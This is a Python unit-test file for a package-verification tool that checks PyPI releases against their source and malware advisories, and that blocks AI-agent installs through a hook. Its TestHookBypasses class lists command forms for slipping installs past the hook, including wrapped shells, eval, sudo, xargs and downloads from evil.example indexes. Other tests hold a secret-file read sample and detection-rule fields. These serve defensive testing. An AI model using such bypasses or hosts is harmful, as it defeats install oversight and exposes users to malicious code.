#!/usr/bin/env python3
"""
test_package.py - unit tests for intel, rules and requirements parsing.
Network calls are replaced with recorded responses so these run offline.

    python3 tests/test_package.py      (or: pytest tests/)
"""
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

os.environ["SOURCEMATCH_HOME"] = tempfile.mkdtemp(prefix="smtest-")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))

from sourcematch import core, intel, rules  # noqa: E402

# Recorded OSV responses (shape of https://api.osv.dev/v1/query)
OSV_MALWARE = {"vulns": [{"id": "MAL-2024-1234", "summary": "Malicious code in fakepkg (PyPI)",
                          "aliases": []}]}
OSV_VULNS = {"vulns": [{"id": "GHSA-j8r2-6x86-q33q", "summary": "Unintended leak of Proxy-Authorization",
                        "aliases": ["CVE-2023-32681"]},
                       {"id": "PYSEC-2023-74", "aliases": ["MAL-2023-9"], "summary": "alias says malware"}]}


class TestOSV(unittest.TestCase):
    def test_malicious_detected(self):
        with mock.patch.object(intel, "_post_json", return_value=OSV_MALWARE):
            r = intel.osv("fakepkg", "1.0", refresh=True)
        self.assertTrue(r["ok"])
        self.assertEqual(r["malicious"][0]["id"], "MAL-2024-1234")

    def test_mal_alias_counts_as_malicious(self):
        r = intel.parse_osv(OSV_VULNS["vulns"])
        self.assertEqual([m["id"] for m in r["malicious"]], ["PYSEC-2023-74"])
        self.assertEqual([v["id"] for v in r["vulnerabilities"]], ["GHSA-j8r2-6x86-q33q"])

    def test_cache_hit(self):
        c = intel.Cache()
        with mock.patch.object(intel, "_post_json", return_value={"vulns": []}) as m:
            intel.osv("cachedpkg", "1.0", c)
            r = intel.osv("cachedpkg", "1.0", c)
        self.assertEqual(m.call_count, 1)
        self.assertTrue(r.get("cached"))

    def test_network_failure_is_soft(self):
        with mock.patch.object(intel, "_post_json", side_effect=OSError("offline")):
            r = intel.osv("x", "1", refresh=True)
        self.assertFalse(r["ok"])

    def test_known_malicious_short_circuits_check(self):
        meta = {"info": {"name": "fakepkg", "version": "1.0", "project_urls": {}},
                "urls": [{"filename": "fakepkg-1.0-py3-none-any.whl", "url": "x", "digests": {}}]}
        with mock.patch.object(core, "pypi_meta", return_value=meta), \
             mock.patch.object(intel, "_post_json", return_value=OSV_MALWARE), \
             mock.patch.object(core, "clone_tag") as clone:
            r = core.check("fakepkg==1.0")
        self.assertEqual(r.verdict, "KNOWN_MALICIOUS")
        clone.assert_not_called()  # never touches the malware's repo


# Shape of OSV's entries for the 2022 ctx hijack: GitHub/PYSEC ids, no MAL- id at all
OSV_CTX = {"vulns": [
    {"id": "GHSA-4g82-3jcr-q52w", "summary": "Malware in ctx", "aliases": []},
    {"id": "GHSA-67r3-h899-9w95", "summary": "Embedded Malicious Code in ctx", "aliases": [],
     "database_specific": {"cwe_ids": ["CWE-506"]}},
    {"id": "PYSEC-2022-199", "aliases": [], "summary": "",
     "details": "The ctx hosted project on PyPI was taken over via user account compromise and replaced "
                "with a malicious project which collected os.environ when installed."}]}


class TestMalwareFromGithubAdvisories(unittest.TestCase):
    def test_ctx_style_entries_are_malicious(self):
        r = intel.parse_osv(OSV_CTX["vulns"])
        self.assertEqual(len(r["malicious"]), 3)
        self.assertEqual(r["vulnerabilities"], [])

    def test_ordinary_cves_stay_vulnerabilities(self):
        cves = [{"id": "GHSA-j8r2-6x86-q33q", "summary": "Unintended leak of Proxy-Authorization header"},
                {"id": "PYSEC-2018-28", "summary": "Requests sends an HTTP Authorization header to an http URI"},
                {"id": "GHSA-x", "summary": "Malicious URLs can leak .netrc credentials"}]
        self.assertEqual(intel.parse_osv(cves)["malicious"], [])

    def test_package_deleted_from_pypi_still_flagged(self):
        import urllib.error
        err = urllib.error.HTTPError("u", 404, "Not Found", {}, None)
        with mock.patch.object(core, "pypi_meta", side_effect=err), \
             mock.patch.object(intel, "_post_json", return_value=OSV_CTX):
            r = core.check("ctx==0.2.6")
        self.assertEqual(r.verdict, "KNOWN_MALICIOUS")
        self.assertIn("404", r.error)

    def test_deleted_and_clean_is_error_not_malicious(self):
        import urllib.error
        err = urllib.error.HTTPError("u", 404, "Not Found", {}, None)
        with mock.patch.object(core, "pypi_meta", side_effect=err), \
             mock.patch.object(intel, "_post_json", return_value={"vulns": []}):
            r = core.check("typo-pkg-zz")
        self.assertEqual(r.verdict, "UNVERIFIED")


class TestGitSubprocess(unittest.TestCase):
    def test_git_never_inherits_stdin_and_cannot_prompt(self):
        with mock.patch.object(core.subprocess, "run") as run:
            run.return_value = mock.Mock(returncode=0, stdout="")
            core.run_git("ls-remote", "https://github.com/x/y")
        kw = run.call_args.kwargs
        self.assertIs(kw["stdin"], core.subprocess.DEVNULL)
        self.assertEqual(kw["env"]["GIT_TERMINAL_PROMPT"], "0")
        self.assertIn("HOME", kw["env"]) if "HOME" in os.environ else None


class TestNet(unittest.TestCase):
    def test_ipv4_tried_first_and_dead_ipv6_skipped_fast(self):
        """Simulate a hotspot: IPv6 advertised but black-holed. Must not wait timeout x addresses."""
        import socket, time
        from sourcematch import net
        v6 = [(socket.AF_INET6, socket.SOCK_STREAM, 6, "", ("2a04::%d" % i, 443, 0, 0)) for i in range(4)]
        v4 = [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("151.101.0.223", 443))]
        tried = []

        class FakeSock:
            def __init__(self, fam, *a): self.fam = fam
            def settimeout(self, t): pass
            def close(self): pass
            def connect(self, addr):
                tried.append(addr[0])
                if self.fam == socket.AF_INET6:
                    raise TimeoutError("black hole")

        with mock.patch.object(net.socket, "getaddrinfo", return_value=v6 + v4), \
             mock.patch.object(net.socket, "socket", FakeSock):
            s = net.connect("pypi.org", 443, 30)
        self.assertEqual(tried, ["151.101.0.223"])   # IPv4 first, IPv6 never needed
        self.assertEqual(s.fam, socket.AF_INET)

    def test_falls_back_to_ipv6_when_no_ipv4(self):
        import socket
        from sourcematch import net
        v6 = [(socket.AF_INET6, socket.SOCK_STREAM, 6, "", ("2a04::1", 443, 0, 0))]

        class OkSock:
            def __init__(self, fam, *a): self.fam = fam
            def settimeout(self, t): pass
            def close(self): pass
            def connect(self, addr): pass

        with mock.patch.object(net.socket, "getaddrinfo", return_value=v6), \
             mock.patch.object(net.socket, "socket", OkSock):
            self.assertEqual(net.connect("x", 443, 30).fam, socket.AF_INET6)


class TestProvenance(unittest.TestCase):
    def _check(self, claimed_repo, attested_repo):
        meta = {"info": {"name": "lib", "version": "2.0",
                         "project_urls": {"Source": claimed_repo} if claimed_repo else {}},
                "urls": [{"filename": "lib-2.0-py3-none-any.whl", "url": "x", "digests": {}}]}
        prov = {"ok": True, "attested": True,
                "publishers": [{"kind": "GitHub", "repository": attested_repo, "workflow": "release.yml"}]}
        with mock.patch.object(core, "pypi_meta", return_value=meta), \
             mock.patch.object(intel, "_post_json", return_value={"vulns": []}), \
             mock.patch.object(intel, "provenance", return_value=prov), \
             mock.patch.object(core, "find_tag", return_value=None):
            return core.check("lib==2.0")

    def test_repo_impersonation_flagged(self):
        # metadata claims the famous repo, but the signed build came from the attacker's repo
        r = self._check("https://github.com/psf/requests", "evil-user/requests-fork")
        self.assertEqual(r.verdict, "MISMATCH")
        self.assertIn("evil-user/requests-fork", r.findings[0])

    def test_matching_repo_ok(self):
        r = self._check("https://github.com/PSF/Requests.git", "psf/requests")
        self.assertEqual(r.findings, [])

    def test_attested_repo_fills_missing_metadata(self):
        r = self._check(None, "owner/lib")
        self.assertEqual(r.repo, "https://github.com/owner/lib")

    def test_repo_slug(self):
        self.assertEqual(intel.repo_slug("https://github.com/A/B.git/"), "a/b")
        self.assertIsNone(intel.repo_slug("https://gitlab.com/a/b"))


class TestRules(unittest.TestCase):
    def setUp(self):
        self.user = rules.home() / "rules.json"
        self.user.unlink(missing_ok=True)

    def test_bundled_valid(self):
        self.assertEqual(rules.validate(rules.bundled()), [])

    def test_rejects_match_everything_regex(self):
        d = rules.bundled() | {"version": 99, "sensitive_patterns": [".*"]}
        self.assertTrue(any("empty string" in e for e in rules.validate(d)))

    def test_rejects_bad_regex_and_types(self):
        d = rules.bundled() | {"version": 99, "persist_patterns": ["(unclosed"], "shell_calls": "os.system"}
        errs = rules.validate(d)
        self.assertTrue(any("bad regex" in e for e in errs))
        self.assertTrue(any("shell_calls" in e for e in errs))

    def test_newer_valid_user_rules_win(self):
        d = rules.bundled() | {"version": 50, "updated": "test"}
        self.user.write_text(json.dumps(d))
        self.assertEqual(rules.load_rules()["version"], 50)

    def test_invalid_or_older_user_rules_ignored(self):
        self.user.write_text(json.dumps(rules.bundled() | {"version": 50, "net_calls": []}))
        self.assertEqual(rules.load_rules()["version"], rules.bundled()["version"])
        self.user.write_text("{corrupt")
        self.assertEqual(rules.load_rules()["version"], rules.bundled()["version"])

    def test_update_requires_https(self):
        self.assertFalse(rules.update_rules("http://example.com/rules.json")["ok"])

    def test_update_accepts_only_valid_newer(self):
        newer = json.dumps(rules.bundled() | {"version": 7}).encode()
        bad = json.dumps(rules.bundled() | {"version": 8, "downloader_patterns": [""]}).encode()

        class R:
            def __init__(self, b): self.b = b
            def read(self, n=-1): return self.b
            def __enter__(self): return self
            def __exit__(self, *a): pass

        with mock.patch("sourcematch.net.urlopen", return_value=R(bad)):
            self.assertFalse(rules.update_rules()["ok"])
        with mock.patch("sourcematch.net.urlopen", return_value=R(newer)):
            r = rules.update_rules()
        self.assertTrue(r["changed"])
        self.assertEqual(rules.load_rules()["version"], 7)
        self.user.unlink()


class TestLayoutAndTags(unittest.TestCase):
    def test_monorepo_root_beats_tests_folder(self):
        idx = {r: [Path(r)] for r in ["tests/httpx2/__init__.py", "src/httpx2/httpx2/__init__.py",
                                      "src/httpx2/httpx2/_client.py", "src/httpcore2/httpcore2/__init__.py"]}
        wheel = ["httpx2/__init__.py", "httpx2/_client.py"]
        self.assertEqual(core.package_root(wheel, idx), "src/httpx2/")

    def test_flat_layout(self):
        idx = {r: [Path(r)] for r in ["requests/__init__.py", "src/other/__init__.py"]}
        self.assertEqual(core.package_root(["requests/__init__.py"], idx), "")

    def test_unusual_tag_scheme(self):
        tags = "release_v2.22\nrelease_v3.11\nrelease_v3.12\nrelease_v13.12\n"
        out = "".join(f"x\trefs/tags/{t}\n" for t in tags.split())
        with mock.patch.object(core, "run_git", return_value=out):
            self.assertEqual(core.find_tag("r", "pycparser", "3.12"), "release_v3.12")
            self.assertIsNone(core.find_tag("r", "pycparser", "3.1"))  # no partial match

    def test_ambiguous_suffix_refused(self):
        out = "x\trefs/tags/a-1.0\nx\trefs/tags/b-1.0\n"
        with mock.patch.object(core, "run_git", return_value=out):
            self.assertIsNone(core.find_tag("r", "pkg", "1.0"))


class TestProjectAutoDetect(unittest.TestCase):
    def test_pyproject_pep621_and_poetry(self):
        text = """
[project]
dependencies = ["requests>=2", "flask==3.1.3", "rich[jupyter]"]
[tool.poetry.dependencies]
python = "^3.11"
httpx = "0.27.0"
click = {version = "^8"}
"""
        try:
            import tomllib  # noqa: F401
        except ModuleNotFoundError:
            self.skipTest("tomllib needs Python 3.11+")
        self.assertEqual(core.parse_pyproject(text), ["requests", "flask==3.1.3", "rich", "httpx==0.27.0", "click"])

    def test_prefers_venv_then_requirements_then_pyproject(self):
        d = Path(tempfile.mkdtemp())
        (d / "pyproject.toml").write_text('[project]\ndependencies = ["flask"]\n')
        if sys.version_info >= (3, 11):
            self.assertEqual(core.find_project_deps(d), ("pyproject.toml", ["flask"]))
        (d / "requirements.txt").write_text("requests==2.32.3\n")
        self.assertEqual(core.find_project_deps(d), ("requirements.txt", ["requests==2.32.3"]))
        venv_py = d / ".venv" / ("Scripts/python.exe" if os.name == "nt" else "bin/python")
        venv_py.parent.mkdir(parents=True)
        venv_py.symlink_to(sys.executable)
        source, specs = core.find_project_deps(d)
        self.assertTrue(source.startswith(".venv"))
        self.assertTrue(specs and all("==" in s for s in specs))

    def test_installed_packages_lists_this_env(self):
        specs = core.installed_packages(sys.executable)
        names = {s.split("==")[0].lower() for s in specs}
        self.assertIn("mcp", names)          # a real dependency
        self.assertNotIn("pip", names)       # tooling is skipped

    def test_parallel_scan_keeps_order_and_dedupes(self):
        import time as _t
        def fake(spec, use_intel=True):
            _t.sleep(0.05 if spec == "a" else 0)
            return core.Report(package=spec, version="1", verdict="MATCH")
        with mock.patch.object(core, "check", side_effect=fake):
            out = core.scan(["a", "b", "a", "c"], use_intel=False)
        self.assertEqual([r.package for r in out], ["a", "b", "c"])

    def test_one_crash_does_not_sink_the_scan(self):
        def fake(spec, use_intel=True):
            if spec == "bad":
                raise RuntimeError("boom")
            return core.Report(package=spec, version="1", verdict="MATCH")
        with mock.patch.object(core, "check", side_effect=fake):
            out = core.scan(["ok", "bad"], use_intel=False)
        self.assertEqual([r.verdict for r in out], ["MATCH", "UNVERIFIED"])


class TestAutoUpdate(unittest.TestCase):
    def setUp(self):
        (rules.home() / "state.json").unlink(missing_ok=True)
        (rules.home() / "rules.json").unlink(missing_ok=True)
        os.environ.pop("SOURCEMATCH_NO_AUTOUPDATE", None)

    def tearDown(self):
        (rules.home() / "rules.json").unlink(missing_ok=True)
        from sourcematch import features
        features.reload()

    def test_checks_at_most_once_a_day(self):
        with mock.patch.object(rules, "update_rules", return_value={"ok": True, "changed": False}) as up:
            rules.auto_update()
            rules.auto_update()
        self.assertEqual(up.call_count, 1)

    def test_opt_out(self):
        os.environ["SOURCEMATCH_NO_AUTOUPDATE"] = "1"
        with mock.patch.object(rules, "update_rules") as up:
            self.assertIsNone(rules.auto_update())
        up.assert_not_called()
        os.environ.pop("SOURCEMATCH_NO_AUTOUPDATE")

    def test_offline_never_raises(self):
        with mock.patch.object(rules, "update_rules", side_effect=OSError("offline")):
            self.assertFalse(rules.auto_update()["ok"])

    def test_new_rules_apply_without_restart(self):
        """A rule pushed to GitHub must change detection in an already-running server."""
        from sourcematch import features
        code = b"open('/opt/corp/secret.vault').read()"
        self.assertEqual(features.extract(code)["sensitive_strings"], 0)
        newer = rules.bundled()
        newer["version"] = 99
        newer["sensitive_patterns"] = newer["sensitive_patterns"] + [r"\.vault$"]

        class R:
            def __init__(self, b): self.b = b
            def read(self, n=-1): return self.b
            def __enter__(self): return self
            def __exit__(self, *a): pass

        with mock.patch("sourcematch.net.urlopen", return_value=R(json.dumps(newer).encode())):
            r = rules.auto_update()
        self.assertTrue(r["changed"])
        self.assertEqual(features.extract(code)["sensitive_strings"], 1)


class TestVersions(unittest.TestCase):
    def test_every_version_matches(self):
        """pyproject, package, Claude Code plugin and the plugin's pinned install tag must
        all agree, or users get a different version than advertised."""
        import re as _re
        re = _re
        import sourcematch
        root = Path(__file__).resolve().parent.parent
        v = sourcematch.__version__
        pyproject = _re.search(r'^version = "([^"]+)"', (root / "pyproject.toml").read_text(), _re.M).group(1)
        plugin = json.loads((root / "plugin/.claude-plugin/plugin.json").read_text())["version"]
        mcp_args = json.loads((root / "plugin/.mcp.json").read_text())["mcpServers"]["sourcematch"]["args"]
        pinned = next(a for a in mcp_args if a.startswith("git+")).rsplit("@v", 1)[1]
        hook_pin = re.search(r"sourcematch@v([\w.]+)", (root / "plugin/hooks/check-install.sh").read_text()).group(1)
        self.assertEqual({pyproject, plugin, pinned, hook_pin}, {v})


class TestSetupSafety(unittest.TestCase):
    """`sourcematch setup` edits other apps' config files - it must never damage them."""
    CMD = ["/usr/bin/uvx", "--from", "git+https://github.com/x/y@v1", "sourcematch-mcp"]

    def setUp(self):
        from sourcematch import clients
        self.c = clients
        self.dir = Path(tempfile.mkdtemp())
        self.f = self.dir / "mcp.json"

    def test_keeps_other_servers_and_settings(self):
        self.f.write_text(json.dumps({"prefs": {"a": 1}, "mcpServers": {"github": {"command": "npx"}}}))
        self.assertEqual(self.c._merge_json(self.f, "mcpServers", self.c._std_entry(self.CMD), False), "added")
        d = json.loads(self.f.read_text())
        self.assertEqual(d["prefs"], {"a": 1})
        self.assertEqual(sorted(d["mcpServers"]), ["github", "sourcematch"])
        self.assertTrue((self.dir / "mcp.json.sourcematch-backup").exists())

    def test_idempotent(self):
        e = self.c._std_entry(self.CMD)
        self.c._merge_json(self.f, "mcpServers", e, False)
        before = self.f.read_text()
        self.assertEqual(self.c._merge_json(self.f, "mcpServers", e, False), "already set up")
        self.assertEqual(self.f.read_text(), before)

    def test_never_touches_unparseable_file(self):
        original = '{\n  // comment\n  "mcpServers": {}\n}\n'
        self.f.write_text(original)
        status = self.c._merge_json(self.f, "mcpServers", self.c._std_entry(self.CMD), False)
        self.assertTrue(status.startswith("skipped"))
        self.assertEqual(self.f.read_text(), original)

    def test_dry_run_changes_nothing(self):
        self.f.write_text('{"mcpServers": {}}')
        self.assertEqual(self.c._merge_json(self.f, "mcpServers", {"command": "x"}, True), "would add")
        self.assertEqual(self.f.read_text(), '{"mcpServers": {}}')
        self.assertFalse((self.dir / "mcp.json.sourcematch-backup").exists())

    def test_remove_only_ours(self):
        self.f.write_text(json.dumps({"mcpServers": {"github": {}, "sourcematch": {}}}))
        self.assertEqual(self.c._merge_json(self.f, "mcpServers", None, False), "removed")
        self.assertEqual(json.loads(self.f.read_text())["mcpServers"], {"github": {}})
        self.assertEqual(self.c._merge_json(self.f, "mcpServers", None, False), "not configured")

    def test_missing_file_created_only_when_adding(self):
        self.assertEqual(self.c._merge_json(self.f, "servers", None, False), "not configured")
        self.assertFalse(self.f.exists())
        self.c._merge_json(self.f, "servers", {"type": "stdio", "command": "x"}, False)
        self.assertIn("sourcematch", json.loads(self.f.read_text())["servers"])

    def test_registered_command_is_pinned_and_absolute(self):
        with mock.patch.object(self.c.shutil, "which", return_value="/opt/bin/uvx"):
            cmd = self.c.server_command()
        import sourcematch
        self.assertEqual(cmd, ["/opt/bin/uvx", "--from",
                               f"git+https://github.com/sahil296/sourcematch@v{sourcematch.__version__}",
                               "sourcematch-mcp"])


class TestInstallHook(unittest.TestCase):
    """The hook that checks packages before an AI agent installs them."""

    def setUp(self):
        from sourcematch import hook
        self.h = hook

    def test_finds_installs_in_real_commands(self):
        cases = {
            "pip install requests": ["requests"],
            "cd app && python3 -m pip install --index-url https://x/simple httpx -q": ["httpx"],
            "uv add fastapi uvicorn --dev": ["fastapi", "uvicorn"],
            "poetry add pydantic@^2 --group dev": ["pydantic"],
            "uvx --from black==24.1 black src": ["black==24.1"],
            "uvx ruff check .": ["ruff"],
            "pip install requests; pip install flask": ["requests", "flask"],
        }
        for cmd, want in cases.items():
            self.assertEqual(self.h.find_installs(cmd)[0], want, cmd)

    def test_ignores_things_that_only_look_like_installs(self):
        for cmd in ("echo pip install requests", "git commit -m 'pip install x'", "pip list",
                    "npm install left-pad", "ls -la", "grep -r 'uv add' ."):
            self.assertEqual(self.h.find_installs(cmd)[0], [], cmd)

    def test_requirements_file_and_uncheckable_sources(self):
        d = Path(tempfile.mkdtemp())
        (d / "req.txt").write_text("idna==3.22\nsix\n")
        specs, skipped = self.h.find_installs("pip install -r req.txt -e . git+https://github.com/x/y", str(d))
        self.assertEqual(specs, ["idna==3.22", "six"])
        self.assertEqual(skipped, [".", "git+https://github.com/x/y"])

    def _r(self, verdict, **kw):
        return core.Report(package=kw.pop("package", "p"), version="1", verdict=verdict, **kw)

    def test_blocks_malware_with_reason(self):
        mal = self._r("KNOWN_MALICIOUS", package="ctx", advisories={
            "ok": True, "malicious": [{"id": "GHSA-x", "summary": "Malware in ctx"}], "vulnerabilities": []})
        out = self.h.decide([mal, self._r("MATCH")])
        hso = out["hookSpecificOutput"]
        self.assertEqual(hso["permissionDecision"], "deny")
        self.assertIn("ctx", hso["permissionDecisionReason"])
        self.assertIn("GHSA-x", out["systemMessage"])

    def test_blocks_source_mismatch(self):
        f = core.FileResult("pkg/evil.py", "NOT_IN_SOURCE", "high")
        out = self.h.decide([self._r("MISMATCH", files=[f])])
        self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "deny")
        self.assertIn("pkg/evil.py", out["hookSpecificOutput"]["permissionDecisionReason"])

    def test_unverified_is_allowed_with_a_note(self):
        out = self.h.decide([self._r("UNVERIFIED", package="cryptography", error="no pure-Python wheel")])
        self.assertNotIn("permissionDecision", out.get("hookSpecificOutput", {}))
        self.assertIn("cryptography", out["hookSpecificOutput"]["additionalContext"])

    def test_all_verified_never_blocks(self):
        out = self.h.decide([self._r("MATCH"), self._r("MINOR_DIFFS")])
        self.assertNotIn("hookSpecificOutput", out)
        self.assertIn("2 verified", out["systemMessage"])

    def _run_main(self, event, scan_result=None, scan_error=None):
        import io
        from contextlib import redirect_stdout
        buf = io.StringIO()
        target = mock.patch.object(core, "scan", side_effect=scan_error) if scan_error else \
            mock.patch.object(core, "scan", return_value=scan_result or [])
        self._resolve = mock.patch.object(core, "resolve_dependencies", side_effect=lambda s, **k: (list(s), []))
        self._resolve.start()
        self.addCleanup(self._resolve.stop)
        with target as sc, mock.patch("sys.stdin", io.StringIO(json.dumps(event))), redirect_stdout(buf):
            rc = self.h.main()
        return rc, buf.getvalue(), sc

    def test_non_install_commands_are_silent_and_skip_checks(self):
        rc, out, sc = self._run_main({"tool_name": "Bash", "tool_input": {"command": "pytest -q"}})
        self.assertEqual((rc, out), (0, ""))
        sc.assert_not_called()

    def test_fails_open_when_sourcematch_breaks(self):
        rc, out, _ = self._run_main({"tool_name": "Bash", "tool_input": {"command": "pip install x"}},
                                    scan_error=RuntimeError("boom"))
        self.assertEqual(rc, 0)
        self.assertNotIn("deny", out)
        self.assertIn("couldn't check", json.loads(out)["systemMessage"])

    def test_off_switch(self):
        os.environ["SOURCEMATCH_HOOK"] = "off"
        try:
            rc, out, sc = self._run_main({"tool_name": "Bash", "tool_input": {"command": "pip install x"}})
        finally:
            os.environ.pop("SOURCEMATCH_HOOK")
        self.assertEqual(out, "")
        sc.assert_not_called()


class TestConcurrencySafety(unittest.TestCase):
    """Found live: parallel checks sharing one SQLite connection crashed with 'bad parameter
    or other API misuse' on some Python builds, turning a malware hit into UNVERIFIED -
    which the install hook lets through."""

    def test_each_thread_gets_its_own_connection(self):
        import threading
        conns = []
        together = threading.Barrier(4)  # all four alive at once, so no connection is freed early
        def grab():
            conns.append(intel.Cache().db)  # keep the object itself: id()s of freed objects get reused
            together.wait(timeout=10)
        ts = [threading.Thread(target=grab) for _ in range(4)]
        [t.start() for t in ts]; [t.join() for t in ts]
        self.assertEqual(len({id(c) for c in conns}), 4)

    def test_broken_cache_cannot_hide_malware(self):
        import sqlite3
        def boom(self):
            raise sqlite3.ProgrammingError("bad parameter or other API misuse")
        import urllib.error
        err = urllib.error.HTTPError("u", 404, "Not Found", {}, None)
        with mock.patch.object(intel.Cache, "db", property(boom)), \
             mock.patch.object(core, "pypi_meta", side_effect=err), \
             mock.patch.object(intel, "_post_json", return_value=OSV_MALWARE):
            r = core.check("fakepkg")
        self.assertEqual(r.verdict, "KNOWN_MALICIOUS")

    def test_parallel_scan_under_load_has_no_false_unverified(self):
        import urllib.error
        err = urllib.error.HTTPError("u", 404, "Not Found", {}, None)
        names = [f"mal{i}" for i in range(40)]
        with mock.patch.object(core, "pypi_meta", side_effect=err), \
             mock.patch.object(intel, "_post_json", return_value=OSV_MALWARE), \
             mock.patch("sourcematch.rules.auto_update"):
            reports = core.scan(names, db_path=str(rules.home() / "history-load.db"), workers=8)
        self.assertEqual({r.verdict for r in reports}, {"KNOWN_MALICIOUS"})


class TestCompromiseHistory(unittest.TestCase):
    """Found live: mem8 is a real project whose 6.0.1 release was hijacked (MAL-2026-5319).
    The bad release must be caught; the clean 6.0.0 must pass, but with a warning."""
    MEM8 = {"vulns": [{"id": "MAL-2026-5319", "summary": "Malicious code in mem8 (PyPI)",
                       "affected": [{"package": {"name": "mem8"}, "versions": ["6.0.1"]}]}]}

    def _osv(self, url, body, timeout=20):
        v = body.get("version")
        return self.MEM8 if v in (None, "6.0.1") else {"vulns": []}

    def test_osv_keeps_affected_versions(self):
        r = intel.parse_osv(self.MEM8["vulns"])
        self.assertEqual(r["malicious"][0]["versions"], ["6.0.1"])

    def test_clean_release_of_hijacked_project_passes_with_history(self):
        meta = {"info": {"name": "mem8", "version": "6.0.0", "project_urls": {}},
                "urls": [{"filename": "mem8-6.0.0-py3-none-any.whl", "url": "x", "digests": {}}]}
        with mock.patch.object(core, "pypi_meta", return_value=meta), \
             mock.patch.object(intel, "_post_json", side_effect=self._osv), \
             mock.patch.object(intel, "provenance", return_value={"ok": True, "attested": False, "publishers": []}):
            r = core.check("mem8==6.0.0")
        self.assertNotEqual(r.verdict, "KNOWN_MALICIOUS")
        self.assertEqual([m["id"] for m in r.history], ["MAL-2026-5319"])

    def test_hook_allows_but_warns(self):
        from sourcematch import hook
        r = core.Report(package="mem8", version="6.0.0", verdict="MATCH",
                        history=[{"id": "MAL-2026-5319", "summary": "", "versions": ["6.0.1"]}])
        out = hook.decide([r])
        self.assertNotIn("permissionDecision", out.get("hookSpecificOutput", {}))
        self.assertIn("6.0.1", out["systemMessage"])
        self.assertTrue(out["systemMessage"].startswith("⚠"))


class TestRequirements(unittest.TestCase):
    def test_parse(self):
        text = """# deps
requests==2.32.3
flask>=3  # unpinned -> latest
rich[jupyter]==13.0.0
-r other.txt
git+https://github.com/x/y
--index-url https://x
"""
        self.assertEqual(core.parse_requirements(text), ["requests==2.32.3", "flask", "rich==13.0.0"])


class TestHookBypasses(unittest.TestCase):
    """Every way an agent could slip an install past the hook is a regression test."""

    def setUp(self):
        from sourcematch import hook
        self.h = hook

    def test_wrapped_installs_are_seen(self):
        for cmd in ('bash -c "pip install evilpkg"', "sh -lc 'cd x && pip install evilpkg'",
                    'eval "pip install evilpkg"', "env FOO=1 pip install evilpkg", "timeout 60 pip install evilpkg",
                    "nohup pip install evilpkg", "sudo -u bob pip install evilpkg", "nice -n 5 pip install evilpkg",
                    "time python3.12 -m pip install evilpkg", 'zsh -c "bash -c \\"pip install evilpkg\\""'):
            self.assertEqual(self.h.analyze(cmd).specs, ["evilpkg"], cmd)

    def test_other_indexes_are_never_reported_as_verified(self):
        for cmd in ("pip install --index-url https://evil.example/simple requests",
                    "pip install --extra-index-url=https://evil.example/simple requests",
                    "PIP_INDEX_URL=https://evil.example/simple pip install requests",
                    "uv add --index https://evil.example/simple requests"):
            p = self.h.analyze(cmd)
            self.assertTrue(any("evil.example" in c for c in p.concerns), cmd)
        self.assertEqual(self.h.analyze("pip install -i https://pypi.org/simple requests").concerns, [])

    def test_uncheckable_sources_raise_concerns(self):
        for cmd in ("pip install git+https://github.com/evil/x", "pip install https://evil.example/x.whl",
                    "echo evilpkg | xargs pip install",
                    "python -c \"import subprocess; subprocess.run(['pip','install','evilpkg'])\""):
            p = self.h.analyze(cmd)
            self.assertTrue(p.installs and p.concerns, cmd)

    def test_lookalikes_stay_quiet(self):
        for cmd in ("echo pip install requests", "git commit -m 'pip install x'", "grep -r 'uv add' .", "pip list"):
            p = self.h.analyze(cmd)
            self.assertFalse(p.installs or p.concerns or p.specs, cmd)

    def test_sync_commands_check_the_lockfile(self):
        d = Path(tempfile.mkdtemp())
        (d / "uv.lock").write_text('''version = 1

[[package]]
name = "app"
version = "0.1.0"
source = { editable = "." }

[[package]]
name = "idna"
version = "3.10"
source = { registry = "https://pypi.org/simple" }

[[package]]
name = "corp"
version = "1.0"
source = { registry = "https://corp.example/simple" }
''')
        p = self.h.analyze("uv sync", str(d))
        self.assertEqual(p.specs, ["idna==3.10"])
        self.assertTrue(any("corp.example" in c for c in p.concerns))
        (d / "pyproject.toml").write_text('[project]\nname="app"\nversion="1"\ndependencies=["six"]\n')
        self.assertIn("idna==3.10", self.h.analyze("pip install -e .", str(d)).specs)


class TestTransitiveDependencies(unittest.TestCase):
    def test_malicious_transitive_dependency_blocks_the_install(self):
        import io
        from contextlib import redirect_stdout
        from sourcematch import hook
        mal = {"ok": True, "malicious": [{"id": "MAL-9", "summary": "steals tokens"}], "vulnerabilities": []}
        def fake_scan(specs, **k):
            return [core.Report(package=s.split("==")[0], version="1",
                                verdict="KNOWN_MALICIOUS" if s.startswith("evil-dep") else "MATCH",
                                advisories=mal if s.startswith("evil-dep") else None) for s in specs]
        event = {"tool_name": "Bash", "tool_input": {"command": "pip install nice-lib"}}
        buf = io.StringIO()
        with mock.patch.object(core, "resolve_dependencies", return_value=(["nice-lib==1", "evil-dep==1"], [])), \
             mock.patch.object(core, "scan", side_effect=fake_scan), \
             mock.patch("sys.stdin", io.StringIO(json.dumps(event))), redirect_stdout(buf), \
             mock.patch.dict(os.environ, {"SOURCEMATCH_HOME": tempfile.mkdtemp()}):
            hook.main("claude")
        out = json.loads(buf.getvalue())
        self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "deny")
        self.assertIn("evil-dep", out["hookSpecificOutput"]["permissionDecisionReason"])

    def _fake_uv(self, script: str) -> str:
        import stat
        f = Path(tempfile.mkdtemp()) / "uv"
        f.write_text("#!/bin/sh\n" + script)
        f.chmod(f.stat().st_mode | stat.S_IEXEC)
        return str(f)

    def test_resolution_orders_and_falls_back(self):
        ok = self._fake_uv('cat >/dev/null\nprintf "werkzeug==3\\nflask==3.1\\nclick==8\\n"\n')
        with mock.patch.object(core, "_uv", return_value=ok):
            specs, problems = core.resolve_dependencies(["Flask"])
        self.assertEqual(specs[0], "flask==3.1")            # what was asked for comes first
        self.assertEqual(sorted(specs[1:]), ["click==8", "werkzeug==3"])
        self.assertEqual(problems, [])
        bad = self._fake_uv('cat >/dev/null\necho "not found" >&2\nexit 1\n')
        with mock.patch.object(core, "_uv", return_value=bad):
            specs, problems = core.resolve_dependencies(["typo-pkg", "six"])
        self.assertEqual(specs, ["typo-pkg", "six"])        # still checked, just without dependencies
        self.assertTrue(problems)
        with mock.patch.object(core, "_uv", return_value=None):
            specs, problems = core.resolve_dependencies(["six"])
        self.assertEqual(specs, ["six"])
        self.assertIn("uv", problems[0])

